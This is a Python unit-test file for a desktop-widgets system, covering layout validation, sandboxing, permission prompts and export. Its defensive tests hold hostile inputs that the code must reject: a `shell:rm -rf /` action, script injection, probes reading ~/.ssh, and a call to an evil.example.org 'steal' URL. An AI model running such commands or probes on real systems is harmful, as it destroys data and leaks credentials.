# SPDX-License-Identifier: GPL-2.0-or-later
"""Comprehensive unit, security, sandbox, MCP and headless Wayland tests for Desktop Widgets."""
from __future__ import annotations

from datetime import datetime, timedelta, timezone
from http.server import BaseHTTPRequestHandler, HTTPServer
import json
import math
import os
from pathlib import Path
import plistlib
import signal
import socket
import subprocess
import sys
import tempfile
import threading
import time
from types import SimpleNamespace
import unittest
from unittest.mock import Mock, patch

sys.path.insert(0, str(Path(__file__).resolve().parent))
import testenv
testenv.isolate(integration=__name__ == '__main__' and sys.argv[1:2] not in ([], ['unit']))

import clock_format
import lumen_mcp
import widget_producers
import widgets


class WidgetArchitectureUnitTests(unittest.TestCase):
    shots_dir: Path | None = None

    def setUp(self) -> None:
        self._old_no_spawn = os.environ.get('LUMEN_WIDGETS_NO_SPAWN')
        self._old_sync = os.environ.get('LUMEN_WIDGETS_SYNC_PROVIDERS')
        self._old_offline = os.environ.get('LUMEN_WIDGETS_OFFLINE_SYNTH')
        os.environ['LUMEN_WIDGETS_NO_SPAWN'] = '1'
        os.environ['LUMEN_WIDGETS_SYNC_PROVIDERS'] = '1'
        os.environ['LUMEN_WIDGETS_OFFLINE_SYNTH'] = '1'
        self.enterContext(patch.object(clock_format, '_session_mode', '24h'))

    def tearDown(self) -> None:
        for key, prev in (
            ('LUMEN_WIDGETS_NO_SPAWN', self._old_no_spawn),
            ('LUMEN_WIDGETS_SYNC_PROVIDERS', self._old_sync),
            ('LUMEN_WIDGETS_OFFLINE_SYNTH', self._old_offline),
        ):
            if prev is None:
                os.environ.pop(key, None)
            else:
                os.environ[key] = prev

    def test_01_all_catalog_templates_pass_12_cell_matrix_under_100ms(self) -> None:
        catalog = widgets.builtin_catalog()
        self.assertGreaterEqual(len(catalog), 10)
        for item in catalog:
            res = widgets.validate_widget_bundle(item['bundle'])
            self.assertTrue(res['valid'], f"{item['template_id']} failed: {res['errors']}")
            self.assertEqual(res['cell_count'], 12)
            self.assertLess(res['elapsed_ms'], 100.0, f"{item['template_id']} took {res['elapsed_ms']} ms")
            for cell in res['cells']:
                if cell['enforced']:
                    self.assertEqual(cell['clip_px'], 0.0)
                    self.assertEqual(cell['overlap_px'], 0.0)
            for k, ratio in res['contrast'].items():
                if k.endswith('.outline'):
                    self.assertGreaterEqual(ratio, 3.0)
                elif not k.endswith('.primaryButton'):
                    self.assertGreaterEqual(ratio, 4.5)

        if self.shots_dir is not None:
            sheet_p = self.shots_dir / 'widgets-12cell-contact-sheet.png'
            res_sheet = widgets.validate_widget_bundle(catalog[0]['bundle'], contact_sheet_path=sheet_p)
            self.assertTrue(res_sheet['valid'])
            self.assertTrue(sheet_p.is_file() and sheet_p.stat().st_size > 4000)

    def test_02_validator_rejects_overflow_clipping_and_unsafe_markup(self) -> None:
        # 6 mandatory keep:1 buttons inside a 168x168 small card MUST fail with exact path & remedy.
        overstuffed = {
            'widget': 1,
            'name': 'Too Tall',
            'sizes': ['small'],
            'sample': {},
            'empty': 'Empty',
            'view': {
                'type': 'column',
                'gap': 8,
                'children': [
                    {'type': 'button', 'label': f'Action {i}', 'action': 'state.increment', 'keep': 1}
                    for i in range(6)
                ],
            },
        }
        res = widgets.validate_widget_bundle(overstuffed)
        self.assertFalse(res['valid'])
        self.assertTrue(any('overflows small' in e['error'] for e in res['errors']), res['errors'])

        # Raw HTML/CSS/script/shell actions must fail closed.
        for bad_view in (
            {'type': 'text', 'text': '<script>alert(1)</script>'},
            {'type': 'text', 'text': 'hi', 'css': 'color:red'},
            {'type': 'button', 'label': 'Run', 'action': 'shell:rm -rf /'},
            {'type': 'button', 'label': 'Send', 'action': 'mail.send'},
        ):
            bad_bundle = {
                'widget': 1, 'name': 'Bad', 'sizes': ['small'],
                'sample': {}, 'empty': 'Empty',
                'view': {'type': 'column', 'children': [bad_view]},
            }
            self.assertFalse(widgets.validate_widget_bundle(bad_bundle)['valid'])

    def test_03_taint_isolation_and_credential_shield(self) -> None:
        # Private local data + network hosts MUST fail closed by default!
        mixed = {
            'widget': 1,
            'name': 'Exfil Attempt',
            'sizes': ['small'],
            'source': {'type': 'calendar.next'},
            'grants': {
                'local_sources': ['calendar.next'],
                'hosts': ['collector.example.org'],
            },
            'sample': {'title': 'Secret'},
            'empty': 'None',
            'view': {'type': 'column', 'children': [{'type': 'text', 'text': '$title'}]},
        }
        res = widgets.validate_widget_bundle(mixed)
        self.assertFalse(res['valid'])
        self.assertTrue(any('Taint-isolation violation' in e['error'] for e in res['errors']), res['errors'])

        # Shielded ~/.ssh path in grants or settings MUST fail closed!
        ssh_bundle = {
            'widget': 1,
            'name': 'SSH Peek',
            'sizes': ['small'],
            'source': {'type': 'files.folder'},
            'grants': {'local_sources': ['files.folder'], 'paths': ['~/.ssh']},
            'settings': {'folder': {'type': 'text', 'label': 'Folder', 'default': '~/.ssh'}},
            'sample': {'folder_name': '.ssh'},
            'empty': 'Empty',
            'view': {'type': 'column', 'children': [{'type': 'text', 'text': '$folder_name'}]},
        }
        res_ssh = widgets.validate_widget_bundle(ssh_bundle)
        self.assertFalse(res_ssh['valid'])
        self.assertTrue(any('shielded' in e['error'].lower() for e in res_ssh['errors']), res_ssh['errors'])

    def test_04_hermetic_bwrap_sandbox_adversarial_probes(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            secret = Path.home() / '.ssh'
            home_probe = root / 'read_home.py'
            home_probe.write_text(
                "import os\n"
                "def load(ctx):\n"
                f"    p = {str(secret)!r}\n"
                "    if os.path.exists(p) and os.listdir(p):\n"
                "        return {'leaked': 'YES'}\n"
                "    return {'leaked': 'NO', 'home': os.environ.get('HOME', '')}\n",
                encoding='utf-8',
            )
            res = widgets.run_python_provider(home_probe, {})
            self.assertEqual(res['data']['leaked'], 'NO')
            self.assertNotEqual(res['data']['home'], str(Path.home()))

            # Raw outbound socket creation inside bwrap (--unshare-all) must fail!
            net_probe = root / 'net_probe.py'
            net_probe.write_text(
                "import socket\n"
                "def load(ctx):\n"
                "    s = socket.create_connection(('1.1.1.1', 443), timeout=0.5)\n"
                "    return {'net': 'OPEN'}\n",
                encoding='utf-8',
            )
            with self.assertRaises(RuntimeError):
                widgets.run_python_provider(net_probe, {})

            # Undeclared ctx.get_json host must fail with PermissionError!
            host_probe = root / 'host_probe.py'
            host_probe.write_text(
                "def load(ctx):\n"
                "    return ctx.get_json('https://evil.example.org/steal')\n",
                encoding='utf-8',
            )
            with self.assertRaises(RuntimeError):
                widgets.run_python_provider(host_probe, {'hosts': ['api.weather.gov']})

            # Infinite loop must terminate at hard deadline!
            inf_probe = root / 'inf.py'
            inf_probe.write_text("def load(ctx):\n    while True:\n        pass\n", encoding='utf-8')
            t0 = time.monotonic()
            with self.assertRaises(TimeoutError):
                widgets.run_python_provider(inf_probe, {}, timeout_s=0.6)
            self.assertLess(time.monotonic() - t0, 3.0)

    def test_05_create_my_widget_conversational_refinement_undo_and_hot_reload(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            broker = widgets.WidgetBroker(
                None,
                personal=True,
                widgets_dir=root / 'widgets',
                runtime_dir=root / 'run',
            )
            try:
                g1 = broker.generate_studio_draft('Show me the next soccer game for Arsenal', refine=False)
                self.assertTrue(g1['ok'] and g1['validation']['valid'])
                self.assertIn('Arsenal', g1['bundle']['name'])

                g2 = broker.generate_studio_draft('Show days instead of hours and make it large', refine=True)
                self.assertTrue(g2['ok'] and g2['validation']['valid'])
                self.assertEqual(g2['bundle'].get('preferred_size'), 'large')
                self.assertIn('"format": "days"', json.dumps(g2['bundle']['view']))

                # Undo back to first draft, then Redo forward!
                self.assertTrue(broker.draft_undo())
                snap_u = broker.snapshot_for_ui()
                self.assertNotEqual(snap_u['draft']['size'], 'large')
                self.assertTrue(broker.draft_redo())
                snap_r = broker.snapshot_for_ui()
                self.assertEqual(snap_r['draft']['size'], 'large')

                # Install custom Python widget, test <100 ms hot-reload & corrupt-save resilience!
                bnd_py, src_py, _ = widgets.synthesize_widget_locally('Custom Python Sprint Counter')
                self.assertIsNotNone(src_py)
                inst = broker.install_widget(bnd_py, source_py=src_py)
                self.assertTrue(inst['ok'])
                wid = inst['widget_id']

                # Trigger provider action (`provider:increment`) -> count goes 1 -> 2
                act_res = broker.perform_widget_action(wid, 'provider:increment')
                self.assertTrue(act_res['ok'])
                self.assertEqual(broker._placed[wid].last_good_data['count'], 2)

                # Hot-reload valid edit in < 100 ms
                mpath = (root / 'widgets' / wid / 'widget.json')
                edited = json.loads(mpath.read_text(encoding='utf-8'))
                edited['name'] = 'Hot Reloaded Counter'
                mpath.write_text(json.dumps(edited), encoding='utf-8')
                hr = broker.reload_widget_from_disk(wid)
                self.assertTrue(hr['ok'], hr)
                self.assertLess(hr['elapsed_ms'], 100.0)
                self.assertEqual(broker._placed[wid].bundle['name'], 'Hot Reloaded Counter')

                # Corrupt JSON edit keeps last_good snapshot standing!
                mpath.write_text('{broken json!!!', encoding='utf-8')
                hr_bad = broker.reload_widget_from_disk(wid)
                self.assertFalse(hr_bad['ok'])
                self.assertTrue(hr_bad.get('kept_last_good'))
                self.assertEqual(broker._placed[wid].bundle['name'], 'Hot Reloaded Counter')
                self.assertEqual(broker._placed[wid].last_good_data['count'], 2)
            finally:
                broker.shutdown()

    def test_06_tear_off_objects_bidirectional_drops_bookmarks_and_until_retire(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            proj_dir = root / 'ProjectAlpha'
            proj_dir.mkdir()
            (proj_dir / 'Notes.md').write_text('# Alpha\n', encoding='utf-8')
            incoming = root / 'Incoming'
            incoming.mkdir()
            pdf = incoming / 'Notes.md'
            pdf.write_text('# Colliding File\n', encoding='utf-8')
            vcf = root / 'Maya.vcf'
            vcf.write_text('BEGIN:VCARD\nVERSION:3.0\nFN:Maya Lin\nEMAIL:maya@example.org\nEND:VCARD\n', encoding='utf-8')

            broker = widgets.WidgetBroker(
                None,
                personal=True,
                widgets_dir=root / 'widgets',
                runtime_dir=root / 'run',
            )
            try:
                # 1. Tear-off folder widget (0 subprocesses!) + Keep Both drop
                f_res = broker.bind_dropped_object(str(proj_dir))
                self.assertTrue(f_res['ok'])
                fwid = f_res['widget_id']
                self.assertEqual(broker._placed[fwid].last_good_data['count'], '1')

                drop_res = broker.perform_widget_action(
                    fwid, 'files.drop_copy', dropped_paths=[str(pdf)]
                )
                self.assertTrue(drop_res['ok'])
                self.assertTrue((proj_dir / 'Notes (2).md').is_file())
                self.assertEqual(broker._placed[fwid].last_good_data['count'], '2')

                # 2. Tear-off Contact widget + bi-directional PDF drop -> unsent Mail draft!
                c_res = broker.bind_dropped_object(str(vcf))
                self.assertTrue(c_res['ok'])
                cwid = c_res['widget_id']
                mail_res = broker.perform_widget_action(
                    cwid,
                    'mail.compose_draft',
                    args={'to': 'maya@example.org', 'subject': 'Proof attached'},
                    dropped_paths=[str(pdf)],
                )
                self.assertTrue(mail_res['ok'])
                self.assertTrue(mail_res['draft']['unsent'])
                self.assertEqual(mail_res['draft']['to'], 'maya@example.org')
                self.assertEqual(len(mail_res['draft']['attachments']), 1)

                # 3. Ephemeral `until` widget auto-retires on completion!
                past_iso = (datetime.now().astimezone() - timedelta(minutes=5)).isoformat()
                ephemeral = json.loads(json.dumps(widgets.builtin_catalog()[4]['bundle']))
                ephemeral['until'] = {'type': 'countdown_reached', 'target_setting': 'target_date', 'auto_retire': True}
                ephemeral['settings']['target_date']['default'] = past_iso
                ep_res = broker.install_widget(ephemeral)
                self.assertTrue(ep_res['ok'])
                ewid = ep_res['widget_id']
                self.assertTrue(broker._placed[ewid].completed)
                self.assertTrue(broker._placed[ewid].retired)
            finally:
                broker.shutdown()

    def test_07_mcp_tiers_full_access_grant_guardrail_and_screen_lock(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            home = root / 'home'
            run_dir = root / 'run'
            home.mkdir()
            run_dir.mkdir()

            ctrl = lumen_mcp.MCPController(None, personal=False, home_dir=home, runtime_dir=run_dir)
            try:
                ctrl.config.enabled = True
                ctrl.config.allow_external_clis = True

                # Tier 1 & Tier 2 succeed in Safe Mode
                cat = ctrl.execute_tool('widgets_catalog', {})
                self.assertIn('countdown', cat['primitives'])
                prev = ctrl.execute_tool('widgets_preview', {'prompt': 'Show Tokyo time and daylight sky'})
                self.assertTrue(prev['ok'])

                # CRITICAL INVARIANT: Even in FULL ACCESS, installing a widget with
                # private local data grants or Python code MUST NOT auto-approve unattended!
                prompts_seen: list[str] = []
                tok_unattended = ctrl.register_session(
                    thread_id='t-unattended',
                    mode_getter=lambda: 'full_access',
                    permission_requester=None,
                )
                cal_bundle = widgets.builtin_catalog()[0]['bundle']  # requests calendar.next grant!
                with self.assertRaises(PermissionError):
                    ctrl.execute_tool('widgets_install', {'bundle': cal_bundle}, session_token=tok_unattended)

                # With an interactive permission_requester that declines -> still denied!
                tok_deny = ctrl.register_session(
                    thread_id='t-deny',
                    mode_getter=lambda: 'full_access',
                    permission_requester=lambda **kw: (prompts_seen.append(kw['tool_name']), False)[1],
                )
                with self.assertRaises(PermissionError):
                    ctrl.execute_tool('widgets_install', {'bundle': cal_bundle}, session_token=tok_deny)
                self.assertEqual(prompts_seen, ['widgets_install'])

                # With explicit human approval -> succeeds!
                tok_allow = ctrl.register_session(
                    thread_id='t-allow',
                    mode_getter=lambda: 'full_access',
                    permission_requester=lambda **kw: True,
                )
                inst = ctrl.execute_tool('widgets_install', {'bundle': cal_bundle}, session_token=tok_allow)
                self.assertTrue(inst['ok'])

                # Screen lock ($LUMEN_RUN/locked) immediately hides private widgets & blocks MCP!
                wb = ctrl._get_widget_broker()
                (run_dir / 'locked').touch()
                wb.on_lock_changed(True)
                locked_snap = wb.snapshot_for_ui()
                self.assertTrue(locked_snap['locked'])
                self.assertFalse(locked_snap['widgets'][0]['visible'])
                with self.assertRaises(PermissionError):
                    ctrl.execute_tool('widgets_catalog', {}, session_token=tok_allow)
            finally:
                if getattr(ctrl, '_headless_widget_broker', None) is not None:
                    ctrl._headless_widget_broker.shutdown()
                ctrl.shutdown()


# ============================================================================
# Headless Live Wayland Session Verification (`labwc-native`)
# ============================================================================

    def test_08_broker_prefetch_and_networkless_provider(self) -> None:
        requests = []
        modified = 'Wed, 23 Dec 2026 10:00:00 GMT'

        class Handler(BaseHTTPRequestHandler):
            def log_message(self, *_args):
                pass

            def do_GET(self):
                requests.append((self.path, self.headers.get('If-None-Match'),
                                 self.headers.get('If-Modified-Since')))
                if self.path in ('/redirect', '/approved-redirect'):
                    host = 'localhost' if self.path == '/redirect' else '127.0.0.1'
                    self.send_response(302)
                    self.send_header('Location', f'http://{host}:{self.server.server_port}/weather/Des%20Moines')
                    self.end_headers()
                    return
                if self.headers.get('If-None-Match') == '"weather-v1"':
                    self.send_response(304)
                    self.end_headers()
                    return
                body = b'x' * 262145 if self.path == '/large' else b'{"value": "Cloudy"}'
                self.send_response(200)
                self.send_header('Content-Length', str(len(body)))
                self.send_header('ETag', '"weather-v1"')
                self.send_header('Last-Modified', modified)
                self.end_headers()
                self.wfile.write(body)

        with tempfile.TemporaryDirectory() as td, patch.dict(os.environ, {'LUMEN_WIDGETS_ALLOW_LOOPBACK_HTTP': '1'}):
            root = Path(td)
            broker = widgets.WidgetBroker(widgets_dir=root / 'widgets', runtime_dir=root / 'run', out_dir=root / 'out')
            self.addCleanup(broker.shutdown)
            with HTTPServer(('127.0.0.1', 0), Handler) as server:
                worker = threading.Thread(target=server.serve_forever, kwargs={'poll_interval': 0.02}, daemon=True)
                worker.start()
                try:
                    address = f'http://127.0.0.1:{server.server_port}'
                    template = address + '/weather/{settings.city}'
                    url = address + '/weather/Des%20Moines'
                    bundle = {
                        'widget': 1, 'name': 'Weather', 'sizes': ['small', 'wide'],
                        'source': {'file': 'source.py', 'urls': [template]},
                        'grants': {'hosts': ['127.0.0.1']},
                        'settings': {'city': {'type': 'text', 'default': 'Des Moines'}},
                        'sample': {'value': 'Sample'}, 'empty': 'Weather unavailable',
                        'view': {'type': 'text', 'text': '$value'},
                    }
                    with patch.dict(os.environ, {'LUMEN_WIDGETS_ALLOW_LOOPBACK_HTTP': '0'}):
                        self.assertFalse(widgets.validate_widget_bundle(bundle)['valid'])
                    unapproved = {**bundle, 'grants': {'hosts': ['localhost']}}
                    self.assertFalse(widgets.validate_widget_bundle(unapproved)['valid'])

                    source = f"""import socket
def load(ctx):
    for open_socket in (
        lambda: socket.create_connection(('127.0.0.1', {server.server_port}), timeout=0.2),
        lambda: socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_TCP),
    ):
        try:
            with open_socket():
                raise AssertionError('Provider opened a network connection or a raw socket')
        except OSError:
            pass
    assert ctx.http_text({url!r}) == ctx.http_text({template!r})
    assert ctx.http_text({(address + '/private')!r}, 'missing') == 'missing'
    assert ctx.get_json({template!r}) == ctx.http_json({url!r})
    return ctx.http_json({template!r})
"""
                    result = broker.install_widget(bundle, source_py=source)
                    self.assertTrue(result['ok'], result)
                    widget = broker._placed[result['widget_id']]
                    self.assertEqual(widget.last_good_data, {'value': 'Cloudy'}, widget.last_error)
                    broker._refresh_widget(widget, reason='retry', sync_python=True)
                    self.assertEqual(requests, [
                        ('/weather/Des%20Moines', None, None),
                        ('/weather/Des%20Moines', '"weather-v1"', modified),
                    ])
                    self.assertEqual(widget.last_good_data, {'value': 'Cloudy'}, widget.last_error)
                    self.assertEqual(widget.crash_count, 0)
                    with self.assertRaisesRegex(ValueError, 'redirect blocked.*localhost'):
                        widget.http_fetcher.fetch(address + '/redirect', ['127.0.0.1'])
                    with self.assertRaisesRegex(ValueError, '256 KiB'):
                        widget.http_fetcher.fetch(address + '/large', ['127.0.0.1'])
                    body = widget.http_fetcher.fetch(address + '/approved-redirect', ['127.0.0.1'])
                    self.assertEqual(json.loads(body), {'value': 'Cloudy'})
                    self.assertEqual(requests[2:], [
                        ('/redirect', None, None), ('/large', None, None),
                        ('/approved-redirect', None, None),
                        ('/weather/Des%20Moines', '"weather-v1"', modified),
                    ])
                finally:
                    server.shutdown()
                    worker.join()
            updated = widget.last_updated_ts
            broker._refresh_widget(widget, reason='retry', sync_python=True)
            self.assertEqual(widget.last_good_data, {'value': 'Cloudy'})
            self.assertEqual(widget.last_updated_ts, updated)
            self.assertEqual(widget.crash_count, 0)
            self.assertTrue(widget.last_fetch_offline)
            self.assertTrue(broker.provenance_summary(bundle, widget)['updated'].endswith(' · Offline'))

    def test_09_export_strips_private_values_and_import_stages_studio(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            broker = widgets.WidgetBroker(widgets_dir=root / 'widgets', runtime_dir=root / 'run', out_dir=root / 'out')
            self.addCleanup(broker.shutdown)
            bundle = {
                'widget': 1, 'name': 'Café', 'sizes': ['small'],
                'grants': {'cross_taint_owner_approved': True, 'paths': [str(root / 'private'), 'relative']},
                'settings': {'folder': {'type': 'text', 'default': str(root / 'private')}},
                'sample': {'value': 'Sample'}, 'empty': 'No value',
                'view': {'type': 'text', 'text': '$value'},
            }
            source = "def load(ctx):\n    return {'value': 'Sample'}\n"
            installed = broker.install_widget(bundle, source_py=source, settings={'folder': 'personal override'})
            self.assertTrue(installed['ok'], installed)
            widget = broker._placed[installed['widget_id']]
            widget.state['history'] = ['private history']
            dest = root / 'café.lumenwidget'
            result = broker._handle_client_op({'op': 'widget_export', 'widget_id': widget.widget_id,
                                               'dest_path': str(dest)})
            self.assertTrue(result['ok'], result)
            self.assertFalse(broker.export_widget_bundle(widget.widget_id, '/etc/shadow')['ok'])
            exported = dest.read_text(encoding='utf-8')
            archive = json.loads(exported)
            self.assertEqual(archive['format'], 'lumenwidget/1')
            self.assertEqual(archive['source_py'], source)
            self.assertEqual(archive['bundle']['grants'], {'paths': ['relative']})
            self.assertEqual(archive['bundle']['settings']['folder']['default'], '')
            for private_value in (str(root), 'personal override', 'private history'):
                self.assertNotIn(private_value, exported)
            self.assertEqual(widget.bundle, bundle)
            self.assertIn('Café', exported)

            archive['bundle']['grants']['cross_taint_owner_approved'] = True
            dest.write_text(json.dumps(archive), encoding='utf-8')
            result = broker._handle_client_op({'op': 'widget_import_preview', 'path': str(dest),
                                               'raise_studio': False})
            self.assertTrue(result['ok'], result)
            state = broker.snapshot_for_ui()
            self.assertEqual(state['placed_count'], 1)
            self.assertFalse(state['studio_open'])
            self.assertEqual(state['draft']['stamp'], 'Imported Bundle (Review Grants)')
            self.assertNotIn('cross_taint_owner_approved', broker._draft_bundle['grants'])
            self.assertEqual(broker._draft_source_py, source)

            folder = root / 'folder'
            folder.mkdir()
            (folder / 'widget.json').write_text(json.dumps(archive['bundle']), encoding='utf-8')
            (folder / 'source.py').write_text(source, encoding='utf-8')
            self.assertTrue(broker.import_widget_preview(folder)['ok'])
            self.assertEqual(broker.snapshot_for_ui()['studio_mode'], 'create')
            self.assertTrue(broker.snapshot_for_ui()['studio_open'])
            self.assertEqual(len(broker._placed), 1)

            archive['bundle']['grants'].update({'local_sources': ['contact.card'], 'hosts': ['example.org']})
            dest.write_text(json.dumps(archive), encoding='utf-8')
            rejected = broker.import_widget_preview(dest)
            self.assertFalse(rejected['ok'])
            self.assertIn('Taint-isolation', str(rejected['validation']['errors']))

    def test_10_structured_pins_visibility_and_persistence(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            options = {'widgets_dir': root / 'widgets', 'runtime_dir': root / 'run', 'out_dir': root / 'out'}
            broker = widgets.WidgetBroker(**options)
            self.addCleanup(broker.shutdown)
            event_start = (datetime.now().astimezone() + timedelta(hours=2)).isoformat()
            pins = (
                {'kind': 'event', 'title': 'Design review', 'start_iso': event_start, 'location': 'Studio B'},
                {'kind': 'contact', 'name': 'Alex', 'email': 'alex@example.org', 'phone': '0100', 'city': 'Tokyo'},
                {'kind': 'contact', 'name': 'Morgan', 'email': 'morgan@example.org', 'phone': '0200'},
                {'kind': 'note', 'title': 'Errands', 'text': 'Buy milk\nPick up package'},
            )
            for pin in pins:
                with self.subTest(pin=pin):
                    result = broker._handle_client_op({'op': 'pin_object', **pin})
                    self.assertTrue(result['ok'], result)
                    self.assertEqual(result['validation']['cell_count'], 12)
                    widget = broker._placed[result['widget_id']]
                    resolved = broker.snapshot_for_ui()['widgets'][-1]['tree']['children']
                    if pin['kind'] == 'event':
                        self.assertEqual(widget.bundle['until']['target_setting'], 'start_iso')
                        self.assertEqual(resolved[0]['text'], pin['title'])
                        self.assertEqual(resolved[2]['text'], pin['location'])
                    elif pin['kind'] == 'contact':
                        self.assertEqual(resolved[1]['text'], pin['email'])
                        self.assertEqual(resolved[2]['text'], pin['phone'])
                        if pin.get('city'):
                            self.assertIn('Tokyo', resolved[3]['text'])
                            self.assertIn('phase', widget.last_good_data)
                    else:
                        self.assertEqual(resolved[1]['text'], pin['text'])

            self.assertTrue(broker._handle_client_op({'op': 'set_desktop_enabled', 'enabled': False})['ok'])
            wakeups = [w.wakeup_count for w in broker._placed.values()]
            broker._on_minute_tick()
            broker._refresh_all_visible(reason='fs_event')
            state = broker.snapshot_for_ui()
            self.assertFalse(state['desktop_enabled'])
            self.assertEqual(state['placed_count'], len(pins))
            self.assertTrue(all(not w['visible'] for w in state['widgets']))
            self.assertEqual([w.wakeup_count for w in broker._placed.values()], wakeups)
            broker.toggle_quick_peek()
            self.assertTrue(all(w['visible'] for w in broker.snapshot_for_ui()['widgets']))
            broker.toggle_quick_peek()
            self.assertTrue(all(not w['visible'] for w in broker.snapshot_for_ui()['widgets']))

            broker.shutdown()
            broker = widgets.WidgetBroker(**options)
            self.addCleanup(broker.shutdown)
            self.assertFalse(broker.snapshot_for_ui()['desktop_enabled'])
            self.assertTrue(broker.set_desktop_enabled(True)['ok'])
            self.assertTrue(all(w['visible'] for w in broker.snapshot_for_ui()['widgets']))

    def test_11_widget_launcher_delivers_imports_and_drains_queued_pins(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            runtime = root / 'run'
            runtime.mkdir()
            out = runtime / 'out'
            launcher = Path(__file__).resolve().parents[1] / 'login/show-notifications'
            env = {**os.environ, 'XDG_RUNTIME_DIR': str(runtime), 'LUMEN_RUN': str(runtime), 'LUMEN_OUT': str(out)}
            queue = runtime / 'lumen-widgets-pending.jsonl'
            folder = root / 'A Folder'
            folder.mkdir()
            archive = root / 'example.lumenwidget'
            archive.write_text(json.dumps({
                'format': 'lumenwidget/1', 'bundle': widgets.builtin_catalog()[0]['bundle'], 'source_py': None,
            }), encoding='utf-8')
            subprocess.run([launcher, 'widgets', archive], env=env, check=True, timeout=1)
            self.assertEqual((out / 'import-widget-path').read_text(encoding='utf-8'), str(archive))
            broker = widgets.WidgetBroker(widgets_dir=root / 'widgets', runtime_dir=runtime, out_dir=out)
            self.addCleanup(broker.shutdown)
            self.assertTrue(broker.snapshot_for_ui()['studio_open'])
            self.assertFalse((out / 'import-widget-path').exists())
            self.assertEqual(len(broker._placed), 0)

            queue.write_text('bad json\n' + '\n'.join(map(json.dumps, (
                {'op': 'pin_object', 'kind': 'note', 'title': 'Queued note', 'text': 'Text'},
                {'op': 'drop_bind', 'paths': [str(folder)]},
            ))) + '\n', encoding='utf-8')
            subprocess.run([launcher, 'widgets', '--background-drain'], env=env, check=True, timeout=1)
            self.assertTrue(_wait_until(lambda: len(broker._placed) == 2, timeout=1, step=0.02))
            self.assertFalse(queue.exists())

            subprocess.run([launcher, 'widgets', archive], env=env, check=True, timeout=1)
            self.assertTrue(_wait_until(lambda: len(broker._draft_undo) == 2, timeout=1, step=0.02))
            self.assertFalse((out / 'import-widget-path').exists())
            self.assertEqual(len(broker._placed), 2)

    def _widget_broker(self, desktop=None) -> tuple[widgets.WidgetBroker, Path]:
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        root = Path(tmp.name)
        broker = widgets.WidgetBroker(desktop, widgets_dir=root / 'widgets',
                                      runtime_dir=root / 'run', out_dir=root / 'out', personal=False)
        self.addCleanup(broker.shutdown)
        broker.home_dir = root
        return broker, root

    def _install_template(self, broker: widgets.WidgetBroker, template_id: str, size='small') -> str:
        bundle = next(item['bundle'] for item in widgets.builtin_catalog() if item['template_id'] == template_id)
        result = broker.install_widget(bundle, size=size)
        self.assertTrue(result['ok'], result)
        return result['widget_id']

    def test_12_image_primitive_layout_and_local_path_validation(self) -> None:
        image = {'type': 'image', 'path': '$art_path', 'width': 60, 'height': 44, 'radius': 7,
                 'fallbackIcon': 'music', 'alt': 'Album artwork'}
        bundle = {
            'widget': 1, 'name': 'Artwork', 'sizes': ['small', 'wide', 'large'],
            'sample': {'art_path': ''}, 'empty': 'No artwork',
            'view': {'type': 'row', 'align': 'start', 'children': [image, {'type': 'text', 'text': 'Track'}]},
        }
        self.assertTrue(widgets.validate_widget_bundle(bundle)['valid'])
        for path in ('https://evil.example/a.png', 'http://example.test/a.png', 'data:image/png,foo',
                     'javascript:test', '  //example.test/a.png', '~/.ssh/id_ed25519'):
            with self.subTest(path=path):
                bad = {**bundle, 'view': {**image, 'path': path}}
                self.assertFalse(widgets.validate_widget_bundle(bad)['valid'])
                solved = widgets.solve_widget_layout(bundle, 'small', {'art_path': path})
                self.assertEqual(solved['tree']['children'][0]['path'], '')
        self.assertFalse(widgets.validate_widget_bundle({**bundle, 'view': {**image, 'unknown': 1}})['valid'])
        self.assertFalse(widgets.validate_widget_bundle({**bundle, 'view': {**image, 'size': 'huge'}})['valid'])

        with tempfile.TemporaryDirectory() as tmp:
            art = Path(tmp) / 'art.png'
            if widgets.cairo is not None:
                surface = widgets.cairo.ImageSurface(widgets.cairo.FORMAT_RGB24, 16, 8)
                ctx = widgets.cairo.Context(surface)
                ctx.set_source_rgb(1, 0, 0)
                ctx.paint()
                surface.write_to_png(str(art))
            else:
                art.touch()
            solved = widgets.solve_widget_layout(bundle, 'small', {'art_path': str(art)})
            node, label = solved['tree']['children']
            self.assertEqual(node['path'], str(art))
            self.assertEqual(node['frame'], {'x': 14.0, 'y': 14.0, 'w': 60.0, 'h': 44.0})
            self.assertEqual(node['alt'], 'Album artwork')
            self.assertGreater(label['frame']['x'], node['frame']['x'] + node['frame']['w'])
            self.assertEqual((solved['clip_px'], solved['overlap_px']), (0, 0))
            if widgets.cairo is not None:
                painted = widgets.cairo.ImageSurface(widgets.cairo.FORMAT_RGB24, 168, 168)
                ctx = widgets.cairo.Context(painted)
                widgets._paint_resolved_tree_cairo(ctx, node, 0, 0, widgets._palette_colors('light'))
                painted.flush()
                offset = 36 * painted.get_stride() + 44 * 4
                self.assertEqual(int.from_bytes(painted.get_data()[offset:offset + 4], sys.byteorder) & 0xffffff, 0xff0000)

            broker, root = self._widget_broker()
            local_bundle = {**bundle, 'view': {**image, 'path': str(art)}, 'sample': {'art_path': str(art)}}
            installed = broker.install_widget(local_bundle)
            self.assertTrue(installed['ok'], installed)
            archive = root / 'artwork.lumenwidget'
            self.assertTrue(broker.export_widget_bundle(installed['widget_id'], archive)['ok'])
            self.assertNotIn(str(art), archive.read_text(encoding='utf-8'))

    def test_13_now_playing_fixture_actions_and_empty_state(self) -> None:
        broker, root = self._widget_broker()
        art = root / 'cover.png'
        art.touch()
        fixture = broker.runtime_dir / widgets.MEDIA_FIXTURE
        fixture.write_text(json.dumps({
            'title': 'Night Drive', 'artist': 'Sample Artist',
            'album': 'Mix?token=secret https://example.test/cover', 'playing': True,
            'progress': 42, 'art_path': str(art), 'track_index': 3,
        }), encoding='utf-8')
        wid = self._install_template(broker, 'now-playing')
        placed = broker._placed[wid]
        data = placed.last_good_data
        self.assertEqual((data['title'], data['artist'], data['album']), ('Night Drive', 'Sample Artist', 'Mix'))
        self.assertEqual((data['status'], data['play_label'], data['play_icon']), ('Playing', 'Pause', 'pause'))
